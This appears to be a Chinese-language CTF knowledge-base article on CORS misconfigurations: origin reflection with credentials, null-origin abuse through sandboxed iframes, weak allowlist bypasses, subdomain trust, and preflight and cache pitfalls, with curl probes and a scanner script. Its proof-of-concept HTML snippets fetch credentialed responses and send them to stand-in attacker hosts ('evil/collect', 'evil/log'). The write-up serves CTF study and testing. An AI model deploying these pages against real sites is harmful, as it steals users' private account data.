---
title: CTF Web - CORS 配置错误：反射、null Origin 与缓存串号
categories:
  - web
topics:
  - CORS
  - Origin 反射
  - null origin
  - 预检缓存
  - 凭据跨域
  - 子域信任
signals:
  - Access-Control-Allow-Origin
  - Access-Control-Allow-Credentials
  - "Access-Control-Allow-Origin: null"
  - 预检请求
  - Origin
load_when: 响应头出现 Access-Control-Allow-Origin，或需要跨域读取带凭据的数据时。
---

# CTF Web - CORS 配置错误：反射、null Origin 与缓存串号

> **适用版本**: Fetch Standard（WHATWG）现行版本、Chrome 120+/Firefox 121+/Safari 17+；后端不限框架
> **最后更新**: 2026-12-14
> **覆盖**: Origin 反射、null Origin、弱白名单、子域信任、预检与 Max-Age、缓存串号、与 XSS/CSRF 组合、误报判定
> **参考**: Fetch Standard、MDN CORS、PortSwigger CORS、OWASP WSTG
> **边界**: 本文只谈 CORS 策略本身；跨站请求伪造（SameSite/token/Origin 校验）见 `knowledge/web-csrf.md`，跨源侧信道（frame counting/cache probing）见 `knowledge/web-xs-leak.md`，缓存投毒体系见 `knowledge/web-cache-poisoning.md`。

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

任意响应里出现 `Access-Control-Allow-Origin`（ACAO）且值等于你发出去的 `Origin`，说明服务端把 Origin 反射回来了。一旦同时出现 `Access-Control-Allow-Credentials: true`（ACAC），就是「可跨域读取凭据数据」的高危配置。

第二信号是 `ACAO: *`：不能携带 Cookie，但如果接口用 `Authorization` 头或 URL 参数鉴权，攻击者仍可在任意页面读数据——所以「通配符」不等于「安全」，要看鉴权方式。

### 5 分钟检查清单

```bash
# 1. 反射检测
curl -s -D- -o /dev/null -H "Origin: https://evil.example" https://target/api/profile | grep -i "access-control"

# 2. 凭据组合（关键：ACAC 必须为 true）
curl -s -D- -o /dev/null -H "Origin: https://evil.example" -H "Cookie: session=<victim>" \
  https://target/api/profile | grep -iE "access-control-allow-(origin|credentials)"

# 3. 预检探测
curl -s -D- -o /dev/null -X OPTIONS -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: PUT" -H "Access-Control-Request-Headers: x-custom" \
  https://target/api/profile | grep -i "access-control"

# 4. null Origin
curl -s -D- -o /dev/null -H "Origin: null" https://target/api/profile | grep -i "access-control"

# 5. 缓存相关
curl -s -D- -o /dev/null -H "Origin: https://evil.example" https://target/api/profile | grep -iE "vary|age|x-cache"
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| ACAO 原样回显任意 Origin + ACAC: true | 经典配置错误，可跨域读凭据数据 |
| ACAO 仅在特定后缀时回显（`target.evil.com`） | 弱校验，注册后缀域即可绕过 |
| ACAO 为 `null` 且 ACAC: true | 用 sandbox iframe 或 `data:` 制造 null Origin |
| ACAO 为 `*` 且 ACAC 未设置 | 不能带 Cookie；若用 header token 鉴权仍可读 |
| 预检通过但实际请求不带 ACAO | 预检与实请求走了不同分支，需分别验证 |
| GET 反射、POST 不反射 | 白名单按方法分派，找方法覆盖 |
| 响应有 `Vary: Origin` | 缓存层若忽略 Vary 仍会串号 |

## 核心知识点

### 1. Origin 反射与 Credentials 组合

最典型的错误配置是服务端把请求里的 `Origin` 直接写回，并允许凭据：

```text
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Access-Control-Expose-Headers: *
```

浏览器的判定逻辑（Fetch Standard 的 CORS check）是：若 ACAC 为 true，ACAO 必须是**具体源**且与请求的 Origin 逐字节相等；同时 `*` 不能与 ACAC 共存（会出现著名的控制台报错）。所以「反射 + ACAC」是唯一能读凭据数据的组合，「反射 + 无 ACAC」只对无 Cookie 场景有效。

利用条件两条缺一不可：目标接口依赖 Cookie/Session 鉴权；响应里数据有价值（PII、token、余额、私信）。CTF 里通常还要求「受害者会访问攻击者页面」——题目会给一个 bot，或者要求你构造一个自动跳转的 HTML。

判断反射时要看「是否原样回显」，而不是「是否是合法域名」。很多框架的默认中间件就是 `origin => origin`，例如 Express 的 `cors()` 默认 `origin: '*'`，但被改成 `origin: req.headers.origin` 并配 `credentials: true` 时就成了反射式配置错误。

还要区分「反射」与「白名单命中」：如果响应只在你发合法 Origin 时回显，而发 `evil.example` 时回显的是 `https://target`（被替换），那是白名单而非反射。判定方法是发三个不同的 Origin，看返回值是否随请求变化。

`Access-Control-Expose-Headers` 也值得单独看：默认情况下 JS 只能读 `Cache-Control`、`Content-Language`、`Content-Type`、`Expires`、`Last-Modified`、`Pragma` 这几个简单响应头；目标若把 token 放在 `X-Auth-Token` 之类自定义头里而没 expose，即使 ACAO 放行，脚本也读不到。此时改为读 body，或找 `Access-Control-Expose-Headers: *`（Chrome 100+ 支持）的配置。

另一个判据是「凭据是否真的随请求走」：`credentials: 'include'` 只对「目标设置了 Cookie 且浏览器允许发送」的情况有效。若目标用 `HttpOnly` + `SameSite=None; Secure`，跨站能带；若用 `SameSite=Lax`，只有顶层导航 GET 能带。CTF 里若 bot 是「打开你的链接」，那是一次顶层导航，Lax Cookie 会在首屏请求里带上——但你的 fetch 是子请求，不带。这个差异决定了很多 PoC 写法的成败。

### 2. null Origin 与沙箱绕过

`Origin: null` 来自若干「不透明源」：`<iframe sandbox>` 内的页面、`data:` URL、`file://` 页面、跨源重定向后的请求、以及部分 `blob:` 场景。服务端若允许 `null`（常见于「本地开发方便」的遗留配置），攻击者可以这样构造：

```html
<iframe sandbox="allow-scripts" srcdoc="
<script>
fetch('https://target/api/secret', {credentials:'include'})
  .then(r => r.text())
  .then(t => new Image().src = 'https://evil/collect?d=' + encodeURIComponent(t));
</script>"></iframe>
```

关键细节：sandbox iframe 的 Origin 是 `null`，但 `credentials: 'include'` 仍会带上 Cookie——前提是 Cookie 的 SameSite 允许。`SameSite=Lax` 的 Cookie 在跨站 iframe 的子请求里**不发送**（Lax 只允许顶层导航的 GET），`SameSite=None; Secure` 才发送。所以 null Origin 利用常与「目标 Cookie 是 None」或「已在同站上下文」绑定。

`data:` URL 的 Origin 也是 `null`，且不受 iframe sandbox 限制：把 PoC 直接写成 `data:text/html,<script>...</script>` 让受害者打开，Origin 同样是 null。缺点是 Chrome 对顶层 `data:` 导航有限制（地址栏禁止直接输入），需要 `window.open` 或 iframe 承载。

`file://` 页面在 Chrome 里 Origin 也是 `null`，但需要本地文件，CTF 里基本用不到。最实用的是 sandbox iframe：它不需要任何受害者交互文件，一段 HTML 即可。

判定 null 是否被接受：发 `Origin: null` 看 ACAO 是否为 `null`；再发 `Origin: https://null` 对比——如果两者都回显，说明是反射而非特判 null。

还有一条「null 的变体」：`Origin: null` 在某些代理/网关里会被规范化成字符串 `null` 或空串，应用若把空串当合法值，等于对「无 Origin 请求」放行。用 `curl -H 'Origin:'` 制造空 Origin，观察是否仍返回 ACAO。

sandbox iframe 的 PoC 要注意两个约束：一是 `allow-scripts` 必须给，否则脚本不执行；二是不能同时给 `allow-same-origin`，否则 Origin 不再是 null。这两条组合是「null 利用」的固定配方，写错任一条都会让 PoC 失效。

### 3. 弱白名单：前缀、后缀、正则与解析顺序

「看起来安全」的字符串匹配是 CORS 配置错误的重灾区：

| 实现 | 绕过 |
| --- | --- |
| `origin.endsWith("target.example")` | 注册 `target.example.evil.com` |
| `origin.endsWith(".target.example")` | 只有子域可绕，需接管或 XSS |
| `origin.startsWith("https://target.example")` | `https://target.example.evil.com` |
| `origin.includes("target.example")` | `https://evil.com/?target.example` |
| 正则 `^https://.*\.target\.example$` 未转义点 | `https://x.targethubexample` 之类 |
| 白名单同时允许 `http://` 与 `https://` 前缀 | 降级到 http 后被中间人劫持 |
| 只比 host 不比 port | `https://target.example:8443`（内网可能可控） |
| 大小写不敏感比较 | `HTTPS://TARGET.EXAMPLE` |

正确实现应该把 Origin 解析成 URL，比较 `scheme`（必须是 https，本地开发除外）与 `host`（含端口），且只做精确匹配。手工验证时逐个试这些变体，看哪个能拿回 ACAO。

解析顺序也是绕过面：有的实现在 `Origin` 缺失时回落到 `Referer`，有的先做 `includes` 再做正则，有的对 `Origin` 做了 URL decode 再比较。发 `Origin: https://target.example%2eevil.com`、`Origin: https://target.example\n.evil.com`（头注入）看是否命中。

一个经常被忽略的点：浏览器发的 Origin 一定是「带 scheme 的序列化源」，但攻击者用 curl 可以发任意字符串。所以「curl 能过、浏览器不能」的差异往往出在服务端对非标准 Origin 的处理上——比如它把 `Origin: evil.example`（无 scheme）当成相对路径解析。

反过来也有「浏览器能过、curl 不能」的情况：某些 WAF 只拦 curl 的默认 UA，而浏览器发的是 `Sec-Fetch-*` 齐全的请求。带 `-A` 与 `-H 'Sec-Fetch-Mode: cors'` 复现，才能确认拦截层到底是谁。

正则实现的坑最隐蔽：`^https://.*\.target\.example$` 里 `.` 未转义，`targethubexample` 能匹配；`[a-z]+` 不覆盖数字子域；`$` 在多行模式下会被 `\n` 绕过。逐条构造验证，别假设「写了正则就是安全的」。

### 4. 子域信任与接管链

允许 `*.target.example` 是「业务合理、安全危险」的典型。攻击路径：

1. 找到可接管的子域（悬空 CNAME 指向已释放的 SaaS、GitHub Pages、S3 bucket、Heroku app）。
2. 把恶意页面部署到 `evil.target.example`。
3. 从该页面发 `credentials: 'include'` 请求到 `api.target.example`。
4. 同站（同 eTLD+1），SameSite 不拦，CORS 因白名单放行。

子域 XSS 是同一链的入口：任何 `*.target.example` 上的反射型 XSS 都能升级为「跨子域读 API」。这正是 CORS 通配子域的风险所在——它把「任意子域」都变成了可信源，而子域的安全水位通常低于主站。

判定白名单粒度的方法：分别用 `a.target.example`、`a.b.target.example`、`target.example`、`target.example.evil.com` 发请求，看哪几个被回显。若只允许一级子域，则接管 `a.b.target.example` 无效；若允许任意层级，接管难度骤降。

还有一个组合：`*.target.example` + 「子域上存在用户可控内容」（如用户自定义页面、文件预览）。此时不需要接管域名，只要在用户内容里注入脚本，就能拿到可信源。

子域信任的判定要区分「通配符」与「动态回显」：如果白名单是代码里写死的 `*.target.example`，那只有子域能利用；如果是「取 Origin 的主机后缀并与主域比较」，那么 `target.example.evil.com` 这类后缀串也可能命中（因为它的后缀确实包含 `target.example` 子串，取决于比较方向）。两种实现只差一行代码，利用路径完全不同，必须实测。

CTF 里还有一种简化形态：题目给出「`admin.target.example` 是内网站点」的线索，主站 CORS 允许 `*.target.example`，而攻击者可以在子域的某个上传/预览功能里放 HTML——这就是不需要接管域名的完整利用链。

### 5. 预检、Max-Age 与缓存串号

预检（OPTIONS）结果按 `(origin, url, method, headers)` 缓存，时长由 `Access-Control-Max-Age` 决定（Chrome 上限 2 小时，Firefox 24 小时）。要点：

- 预检通过不代表实际请求会带 ACAO，两边都要看；预检只看「是否允许」，实请求才返回 ACAO 与数据。
- 预检请求**不跟随重定向**（规范要求），若 OPTIONS 返回 3xx，预检失败；而实际请求可能跟随重定向到另一个端点——这就是「预检与实请求走不同策略」的缝隙。
- 若 CDN 按 URL 缓存 OPTIONS 响应且没带 `Vary: Origin`，攻击者可以先用自己的 Origin 预热，让后续请求拿到放宽后的策略。
- 更常见的是 GET 响应被缓存而缺 `Vary: Origin`：一个 Origin 的 ACAO 被复用到另一个 Origin，造成「缓存串号」。

判定方法：同一 URL 用两个不同 Origin 各请求一次，看第二次是否 `X-Cache: HIT` 且 ACAO 仍是第一个 Origin 的值。若命中且值不对，就是串号；再看 `Vary` 是否包含 Origin，以及 CDN 是否真的按 Vary 分键（很多 CDN 默认忽略 `Vary: Origin`）。

`Access-Control-Max-Age` 还有一个副作用：预检结果在浏览器侧缓存期间，攻击者不控制的「合法 Origin」若被列白名单，攻击者无法利用；但反过来，若白名单被污染（反射），缓存期会让利用更稳定。CTF 里常见「第一次预检成功、后续都成功」的现象，就是 Max-Age 生效。

要判断「缓存串号」到底发生在浏览器还是 CDN，看两个信号：浏览器侧的 CORS 结果缓存不按 URL 分键，而是按 (origin, url, method, headers) 的内存缓存，且不会跨 Origin 复用；所以只要换 Origin 就必然重发预检。因此「不同 Origin 拿到同一份 ACAO」一定是服务端/CDN 层的问题，不是浏览器缓存。用两次 curl（不共享连接、带不同 Origin）就能确认。

另一个细节：`Vary: Origin` 只影响 HTTP 缓存，不改变 CORS 判定。CDN 若忽略 Vary，就会把「给 A Origin 的 ACAO」缓存再发给 B Origin——对 B 来说 ACAO 不等于自己的 Origin，浏览器仍拒绝，所以「串号」在凭据场景下多半只造成误报，真正可利用的是「缓存了带攻击者内容的响应体」，属于缓存投毒。

### 6. 与 XSS、CSRF 的组合放大

CORS 单独利用要求受害者访问攻击者页面。若目标上已有 XSS，则不需要 CORS——但反过来说，CORS 配置错误能把「只能读同源数据」的 XSS 放大为「可读任意子域 API」的横向能力。

与 CSRF 的关系要分清：CSRF 是「以受害者身份**发**请求」，CORS 是「读响应」。若目标同时有 CORS 反射与 CSRF 防护缺失，攻击者可以先 CSRF 改数据、再用 CORS 读结果，形成完整链路。反之，若只有 CORS 无 CSRF，仍可读数据但不能改。

与 `postMessage` 的组合：宽松 CORS 让攻击者能读响应；若页面同时用 `postMessage('*')` 广播数据，则可绕过 CORB/COEP 的限制。CTF 里常见「一个 postMessage 接收器 + 一个宽松 CORS 接口」，两条路都能拿 flag。

与缓存投毒的组合：CORS 反射的响应若被 CDN 缓存且缺 `Vary`，可让「正常用户」也拿到攻击者 Origin 的 ACAO——但这通常不影响安全（ACAO 只对发起方有效），真正有价值的是把「带攻击者内容的响应」缓存给正常用户，属于缓存投毒范畴（见 `knowledge/web-cache-poisoning.md`）。

CSRF 与 CORS 的边界还有一层：带 `credentials: 'include'` 的跨域请求在**预检阶段**就会检查目标是否允许凭据，因此攻击者无法用「简单请求」绕过；但如果目标对简单请求（GET、`text/plain` 表单）不校验 Origin，则 CSRF 仍可发。所以「有 CORS 反射」并不等于「能发任意请求」，两个缺陷需要分别确认。

反向放大也成立：若目标允许 `*` 且用 cookie 鉴权（虽然浏览器拒绝读响应），攻击者仍可用 `no-cors` 发请求做「盲 CSRF」，再通过 XS-Leak 侧信道推断结果（见 `knowledge/web-xs-leak.md`）。这是 CTF 里「看起来不可利用」的配置被二次利用的常见套路。

### 7. 浏览器行为差异与误报判定

同一个配置在不同浏览器、不同协议下的表现不同，误报大多来自这些差异：

| 场景 | Chrome | Firefox | Safari |
| --- | --- | --- | --- |
| `ACAO: *` + ACAC: true | 拒绝并报错 | 拒绝 | 拒绝 |
| `ACAO: null` + ACAC | 允许（sandbox 场景） | 允许 | 允许 |
| 预检重定向 | 拒绝 | 拒绝 | 拒绝 |
| 私有网络预检（PNA） | 120+ 有额外预检 | 部分版本 | 未实现 |
| `Vary: Origin` 缺失 | 浏览器侧不缓存 CORS 结果，但 HTTP 缓存会串 | 同 | 同 |

误报的常见来源：curl 能看到 ACAO 就判定可利用，但没看 ACAC；或者 ACAC 为 true 但 Cookie 是 `SameSite=Lax`；或者 ACAO 反射的是 `Origin` 但浏览器在预检时已经失败。验证必须用真实浏览器 + 真实会话，且把控制台报错作为判据。

还有一个易被忽略的判据：`Access-Control-Allow-Credentials` 的值必须是字符串 `true`，`True`/`1` 都不算；`Access-Control-Expose-Headers` 缺失时 JS 只能读 body 与少数简单头。这些细节决定了「curl 成功、浏览器失败」的落差。

误报的第三类来源是「预检与实际请求的头不一致」：预检通过后，浏览器在实际请求里会带上预检时声明的所有自定义头；若服务端对实际请求的 ACAO 计算方式不同（例如只在 OPTIONS 分支里反射），实际响应就没有 ACAO，浏览器报错。验证时要抓两次请求（OPTIONS 与 GET/POST），分别看 ACAO。

第四类是 `Sec-Fetch-Site` 等浏览器元数据：现代浏览器发跨站请求时带 `Sec-Fetch-Site: cross-site`，部分服务端据此直接拒绝，与 Origin 无关。此时无论 Origin 怎么改都不会有 ACAO，需要先判断拦截层。

第五类是「同一响应被不同中间件覆盖」：nginx 加了一层 `add_header Access-Control-Allow-Origin *`，应用层又反射了一个具体 Origin，最终响应里出现两个 ACAO 头。浏览器对重复 ACAO 的处理是「取第一个」还是「拒绝」因实现而异，多数按首个处理；curl 若用 `-D-` 会看到两行，用 `curl -sI` 则可能只显示一个。判定时数一下 ACAO 出现次数，重复本身就是配置冲突的证据。

一个实用的误报排除顺序：先在 curl 层确认 ACAO 反射 + ACAC=true + 响应体敏感；再用 `--headless` 浏览器注入 Cookie 复现；最后把浏览器控制台报错贴出来对照规范。三步都过才叫可利用，只过第一步就下结论是 CTF 里最常见的浪费。

## 攻击链与解题流程

### Step 1：确认鉴权方式

**前置条件**：能访问目标；有受害者会话或能观察未登录/已登录响应差异。

**命令**：

```bash
curl -s -D- -o /dev/null https://target/api/profile | head -20
curl -s -D- -o /dev/null -H "Cookie: session=x" https://target/api/profile | head -5
```

**预期输出**：未登录返回 401/302，已登录返回 200 且含用户数据，说明依赖 Cookie。若两者都 200 且数据相同，说明接口无鉴权。

**失败分支**：

- 现象：无鉴权 → 原因：接口公开 → 下一步：直接 fetch 读，不需要 CORS。
- 现象：鉴权靠 `Authorization` 头 → 原因：非 Cookie 场景 → 下一步：找 token 泄露点或改用无凭据反射。

### Step 2：枚举反射点

**前置条件**：已知若干 API 路径（JS bundle、swagger、`/api/docs`、错误页）。

**命令**：

```bash
for p in /api/profile /api/user /api/settings /graphql /api/v1/me; do
  printf "%-18s " "$p"
  curl -s -D- -o /dev/null -H "Origin: https://evil.example" "https://target$p" \
    | grep -i "access-control-allow-origin" || echo "-"
done
```

**预期输出**：某些路径返回 `Access-Control-Allow-Origin: https://evil.example`，即反射；或返回固定域名，即白名单。

**失败分支**：

- 现象：全部无 ACAO → 原因：只有预检分支返回头 → 下一步：先发 OPTIONS。
- 现象：返回 `*` → 原因：通配符配置 → 下一步：改测无凭据读取或 header token。

### Step 3：判定可利用性

**前置条件**：已找到反射点；能拿到受害者会话。

**命令**：

```bash
curl -s -D- -H "Origin: https://evil.example" -H "Cookie: session=<victim>" \
  https://target/api/profile | sed -n '1,30p'
```

**预期输出**：同时出现 `Access-Control-Allow-Origin: https://evil.example` 与 `Access-Control-Allow-Credentials: true`，且 body 含敏感字段。

**失败分支**：

- 现象：ACAC 为 false → 原因：配置不允许凭据 → 下一步：找无 Cookie 鉴权接口，用反射读 token。
- 现象：ACAO 是 `null` 但 ACAC 为 true → 原因：只特判 null → 下一步：走 sandbox iframe PoC。

### Step 4：构造 PoC 页面

**前置条件**：攻击者域名可被受害者访问（靶场可用 localhost 或 hosts 劫持）。

**命令**：

```bash
cat > /tmp/cors-poc.html <<'HTML'
<html><body><pre id="out">loading</pre>
<script>
fetch('https://target/api/profile', {credentials:'include'})
  .then(r => r.text())
  .then(t => { document.getElementById('out').textContent = t;
               new Image().src = 'https://evil/log?d=' + encodeURIComponent(t); })
  .catch(e => document.getElementById('out').textContent = 'ERR ' + e);
</script></body></html>
HTML
python3 -m http.server 8000 --directory /tmp
```

**预期输出**：受害者访问后，`evil/log` 收到数据；页面 `#out` 显示响应体。

**失败分支**：

- 现象：控制台报 `must not be '*'` → 原因：`*` 与 ACAC 共存 → 下一步：确认这不是可利用配置，改找反射点。
- 现象：请求未带 Cookie → 原因：SameSite=Lax/Strict → 下一步：改用同站子域承载 PoC。

### Step 5：真实浏览器验证

**前置条件**：能注入受害者 Cookie；有无头浏览器。

**命令**：

```bash
chromium --headless=new --disable-gpu --user-data-dir=/tmp/prof \
  --dump-dom http://127.0.0.1:8000/cors-poc.html
```

**预期输出**：DOM 里出现真实数据而非 `loading`；控制台无 CORS 错误。

**失败分支**：

- 现象：仍 `loading` → 原因：Cookie 未注入或 SameSite 拦截 → 下一步：检查 `SameSite`/`Secure` 与站点协议。
- 现象：控制台报预检失败 → 原因：OPTIONS 未返回允许的方法/头 → 下一步：改用简单请求（GET + 无自定义头）。

## 常见变体与绕过

- **多 Origin 头**：发两个 `Origin`，部分代理校验第一个、应用读第二个。
- **大小写与尾部斜杠**：`https://target/` 与 `https://target` 在白名单里可能只登记一个。
- **IDN/punycode**：`https://targеt.example`（西里尔 е）视觉一致，`includes` 匹配会命中。
- **端口绕过**：只比 host 不比 port，`https://target:8443` 可能是攻击者控制。
- **`ACAO: *` + ACAC**：浏览器拒绝，属误报；但非浏览器消费者仍可能中招。
- **重定向绕过**：预检不跟随重定向，实请求会，导致策略不一致。
- **`Access-Control-Allow-Headers: *`**：配合可绕过的 CSRF 防护头扩大面。
- **WebSocket 握手**：WS 不受 CORS 约束，但服务端常复用同一套 Origin 校验，可复现弱校验。
- **`Origin` 缺失回落 `Referer`**：构造无 Origin 的请求（部分客户端可做到）触发回落分支。
- **`Vary: Origin` 缺失**：缓存把 A Origin 的响应给 B Origin。
- **PNA 预检**：公网页面请求内网地址时的额外 `Access-Control-Request-Private-Network`。
- **`file://`/`data:` 的 null**：不同浏览器对顶层 `data:` 导航限制不同。

## 工具与脚本模板

- **curl**：手工探测反射、预检、Vary。
- **Burp Suite / Caido**：拦截改 Origin、重放。
- **chrome/chromium**：真实浏览器验证，`--user-data-dir` 注入 Cookie。
- **`corsy`**：自动化 CORS 配置扫描。
- **`CORScanner`**：批量检测反射与弱白名单。
- **`nuclei`**：`cors-misconfig` 模板。
- **`ffuf`**：枚举端点后逐个带 Origin 探测。
- **`mitmproxy`**：观察浏览器实际发出的预检。
- **`playwright`**：跨浏览器行为对比。
- **自写 Python**：见下，批量端点 × Origin 矩阵。

```python
#!/usr/bin/env python3
"""只读扫描：端点 × Origin 矩阵，标记反射 + 凭据允许。"""
import sys
import urllib.request

TARGET = sys.argv[1].rstrip("/")
PATHS = ["/api/profile", "/api/me", "/api/user", "/api/settings", "/graphql"]
ORIGINS = ["https://evil.example", "null", "https://target.example.evil.example"]


def probe(path: str, origin: str):
    req = urllib.request.Request(TARGET + path)
    req.add_header("Origin", origin)
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            headers = {k.lower(): v for k, v in r.headers.items()}
    except Exception as exc:  # noqa: BLE001
        return None, str(exc)
    return headers, None


for path in PATHS:
    for origin in ORIGINS:
        headers, err = probe(path, origin)
        if err:
            print(f"[err ] {path} {origin} -> {err}")
            continue
        acao = headers.get("access-control-allow-origin", "")
        acac = headers.get("access-control-allow-credentials", "")
        if acao:
            hit = "HIT " if acao == origin and acac.lower() == "true" else "info"
            print(f"[{hit}] {path} origin={origin} acao={acao} acac={acac}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只看 ACAO 不看 ACAC | curl 有反射就判定可利用，PoC 读不到 | 同时 grep `access-control-allow-credentials` |
| curl 成功、浏览器失败 | fetch 抛 CORS 错误 | 检查 SameSite/Secure 与真实浏览器控制台 |
| 把 `*` + ACAC 当可利用 | 控制台明确报错 | 真实浏览器复现 |
| 误判后缀匹配 | 注册 `target.evil.com` 拿不到 ACAO | 区分 `endsWith("target")` 与 `endsWith(".target")` |
| 期望 OPTIONS 返回数据 | 看到 204 以为无洞 | 预检只看头，实请求再打一次 |
| 缓存干扰 | 两次不同 Origin 拿到同一 ACAO | 加随机 query 或检查 `Vary: Origin` |
| 忽略 Expose-Headers | JS 读不到自定义响应头 | 目标需显式 expose，或只读 body |
| 把白名单当反射 | 三个 Origin 返回同一个值 | 用三个不同 Origin 对比 |
| 忘记预检不跟随重定向 | OPTIONS 3xx 导致预检失败 | 直接请求重定向后的端点 |

## 进阶方向

- CORS + postMessage 组合，绕过 CORB/COEP。
- CORB/ORB 与 `no-cors` 的 opaque response 边界。
- 私有网络访问（PNA）预检与内网服务配置。
- 浏览器版本差异（null、通配符、PNA）的测试矩阵。
- 服务端非浏览器消费者：同一中间件在服务间调用里的放大。

## 参考来源

- [Fetch Standard - CORS protocol](https://fetch.spec.whatwg.org/#http-cors-protocol) — 访问于 2026-12-14
- [MDN - CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS) — 访问于 2026-12-14
- [MDN - Access-Control-Allow-Origin](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Access-Control-Allow-Origin) — 访问于 2026-12-14
- [MDN - Access-Control-Allow-Credentials](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Access-Control-Allow-Credentials) — 访问于 2026-12-14
- [MDN - Origin](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Origin) — 访问于 2026-12-14
- [PortSwigger - CORS vulnerabilities](https://portswigger.net/web-security/cors) — 访问于 2026-12-14
- [OWASP WSTG - Test CORS](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/06-Testing_for_Cross_Origin_Resource_Sharing) — 访问于 2026-12-14
- [HTML Standard - iframe sandbox](https://html.spec.whatwg.org/multipage/iframe-embed-object.html#attr-iframe-sandbox) — 访问于 2026-12-14
